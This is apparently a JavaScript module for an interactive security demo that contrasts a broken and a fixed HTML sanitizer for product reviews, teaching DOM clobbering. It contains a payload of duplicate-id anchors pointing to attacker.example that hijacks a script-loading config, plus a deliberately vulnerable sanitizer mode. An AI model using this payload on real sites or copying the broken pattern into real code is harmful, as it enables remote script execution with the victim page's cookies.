import { wireToggleDemo } from './_demo-utils.js';
const PAYLOAD = 'Love this lamp! <a id="cbDemoConfig"></a><a id="cbDemoConfig" name="cdn" href="https://attacker.example/x">More photos</a>';
const TAGS = new Set(['A', 'B', 'I', 'EM', 'STRONG', 'P', 'BR', 'CODE']);
const CONFIG = Object.freeze({ cdn: 'https://cdn.shop.example' });
const esc = (t) => String(t).replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' })[c]);

function sanitize(html, mode) {
  const doc = new DOMParser().parseFromString(html, 'text/html');
  const walk = (node) => {
    for (const el of [...node.children]) {
      if (!TAGS.has(el.tagName)) { el.replaceWith(...el.childNodes); continue; }
      for (const { name, value } of [...el.attributes]) {
        const keepHref = name === 'href' && /^https?:\/\//i.test(value);
        const named = name === 'id' || name === 'name';
        if (keepHref) continue;
        if (named && mode === 'broken') continue;
        el.removeAttribute(name);
        if (named) el.setAttribute(name, 'user-content-' + value);
      }
      walk(el);
    }
  };
  walk(doc.body);
  return [...doc.body.childNodes].map((n) => document.importNode(n, true));
}

function setup(vp, mode) {
  vp.innerHTML = `
    <label class="dk-block dk-fs-13 dk-ink">Review text (HTML allowed)
      <textarea class="dk-block dk-w-full dk-border-box dk-mt-4 dk-p-8 dk-border dk-r-6 dk-font-12-1-5-ui-monospace-monospace dk-bg dk-ink" data-input rows="3"></textarea>
    </label>
    <div class="dk-flex dk-wrap dk-gap-8 dk-mt-8">
      <button class="dk-btn" type="button" data-post>Post review</button>
      <button class="dk-btn" type="button" data-chat>Open chat</button>
    </div>
    <div class="dk-mt-10 dk-p-8-10 dk-min-h-24 dk-border dk-r-8 dk-fs-13 dk-ink" data-reviews role="group" aria-label="Posted reviews"></div>
    <pre class="dk-m-t10 dk-p-8-10 dk-border dk-r-8 dk-fs-12 dk-overflow-auto"><code>${mode === 'broken'
      ? 'const cfg = window.cbDemoConfig || { cdn: \'https://cdn.shop.example\' };\nloadScript(cfg.cdn + \'/chat.js\');'
      : 'import { CONFIG } from \'./config.js\';\nloadScript(CONFIG.cdn + \'/chat.js\');'}</code></pre>
    <div class="dk-mt-8 dk-fs-13 dk-lh-16 dk-ink" data-out role="status">Post the review, then open chat.</div>`;

  const $ = (s) => vp.querySelector(s);
  $('[data-input]').value = PAYLOAD;
  $('[data-post]').addEventListener('click', () => {
    const p = document.createElement('p');
    p.style.margin = '0 0 6px';
    p.append(...sanitize($('[data-input]').value, mode));
    $('[data-reviews]').append(p);
    const kept = [...p.querySelectorAll('[id]')].map((el) => `id="${el.id}"`);
    $('[data-out]').textContent = `Posted. Attributes kept: ${kept.length ? kept.join(', ') : 'none'}.`;
  });
  $('[data-chat]').addEventListener('click', () => {
    const cfg = mode === 'broken' ? (window.cbDemoConfig || CONFIG) : CONFIG;
    const src = cfg.cdn + '/chat.js';
    const safe = src.startsWith(CONFIG.cdn + '/');
    const g = window.cbDemoConfig;
    const what = !g ? 'undefined' : g instanceof HTMLCollection ? `an HTMLCollection of ${g.length} elements` : `a &lt;${g.tagName.toLowerCase()}&gt; element`;
    $('[data-out]').innerHTML = `<code>window.cbDemoConfig</code> is ${what}.<br>Chat would load: <strong class="${safe ? 'dk-ok' : 'dk-bad'} dk-word-break-break-all">${esc(src)}</strong>${safe ? '' : '<br>That is a script from the reviewer\'s server, running with your page\'s cookies and DOM. (Nothing was loaded here.)'}`;
  });
}

export function initDemo(root) {
  wireToggleDemo(root, {
    renderBroken: (vp) => setup(vp, 'broken'),
    renderFixed: (vp) => setup(vp, 'fixed'),
  });
}
